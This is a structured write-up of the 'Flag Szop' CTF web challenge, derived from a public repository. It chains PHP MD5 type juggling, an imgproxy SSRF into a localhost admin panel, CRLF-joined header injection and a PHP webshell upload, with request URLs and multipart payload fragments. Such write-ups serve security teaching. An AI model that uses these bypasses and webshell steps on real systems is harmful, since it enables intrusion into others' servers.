# Flag Szop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F77A88A257F54F0F`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/ecsc/web/flag-szop/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/ecsc/web/flag-szop/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge involves exploiting a PHP type juggling vulnerability, bypassing SSRF protection, and navigating proxy header limitations to upload and execute a PHP webshell. TL;DR: Exploit MD5 hash comparison with loose equality, use imgproxy SSRF to access localhost-only admin panel, discover that multiple header= parameters don't work in the proxy, combine headers into a single parameter with \r\n separator, upload PHP shell with password+file in one multipart request, execute /var/www/html/readflag binary.

## Concept

Reproduce the documented solution for Flag Szop and recover the flag.

## Objective

Reproduce the documented solution for Flag Szop and recover the flag.

## Prerequisites

- Python 3 with requests library curl Browser developer tools

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- Initial Reconnaissance
- 1. PHP Type Juggling (Critical)
- Challenge 2: Multipart Request with Password and File
- Challenge 3: The Proxy Header Bug (Critical Discovery!)

## Tools

curl, python, file

## Phases

### recon: Initial Reconnaissance

The challenge presents a web application with an image proxy at /imgproxy. Looking at the source code (script.php), we identified the admin panel at /admin with several security checks: 1. Accept-Language Check: Must contain "id" (Indonesian) 2. IP Address Check: Must be from 127.0.0.1 or ::1 (localhost only) 3. Password Authentication: Checks MD5 hash against 0e198271987298738473298472398488 4. File Upload: After authentication, allows uploading files with preserved extensions The imgproxy allo

**Expected:** /imgproxy?url=http://127.0.0.1/admin&method=POST&data=...&header=...

### analysis: 1. PHP Type Juggling (Critical)

The password check uses loose comparison: The hash 0e198271987298738473298472398488 starts with 0e followed by only digits. PHP interprets this as scientific notation (0 × 10^...). Any password whose MD5 also starts with 0e followed by digits will equal 0. Magic password found: 240610708 → MD5: 0e462097431906509019562988736854

```php
if (md5($_POST['pass']) != $szop_pass_hash)
```

### analysis: Challenge 2: Multipart Request with Password and File

Idea: Send a multipart POST that contains both: pass field with value 240610708 file field with our PHP shell Problem: When we tried to add a Content-Type header for multipart: The Accept-Language check started failing!

**Expected:** &header=Accept-Language:%20id&header=Content-Type:%20multipart/form-data

### recon: Challenge 3: The Proxy Header Bug (Critical Discovery!)

Debugging process: 1. Simple auth works: ✓ ?url=...&method=POST&data=pass=240610708&header=Accept-Language:%20id 2. Adding second header fails: ✗ ?url=...&data=...&header=Accept-Language:%20id&header=Content-Type:... Discovery: The imgproxy only supports ONE header= parameter! When you add a second one, it ignores or overwrites the first. Solution: Combine multiple headers into a single parameter using \r\n (URL encoded as %0D%0A):

**Expected:** header=Accept-Language:%20id%0D%0AContent-Type:%20multipart/form-data;%20boundary=...

### exploitation: Final Exploit

1. Construct multipart body with both password and file: 2. Combine headers in single parameter: 3. Send request through imgproxy: 4. Extract filename from "OK: /img/xxxxx.php" response 5. Execute commands via uploaded shell:

**Expected:** --boundary
Content-Disposition: form-data; name="pass"

240610708
--boundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/x-php

--boundary--
...
Accept-Language:%20id%0D%0AContent-Type:%20multipart/form-data;%20boundary=boundary
...
/imgproxy?url=http://127.0.0.1/admin&method=POST&header=&data=
...
/img/xxxxx.php?c=/var/www/html/readflag

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/ecsc/web/flag-szop/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/ecsc/web/flag-szop/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
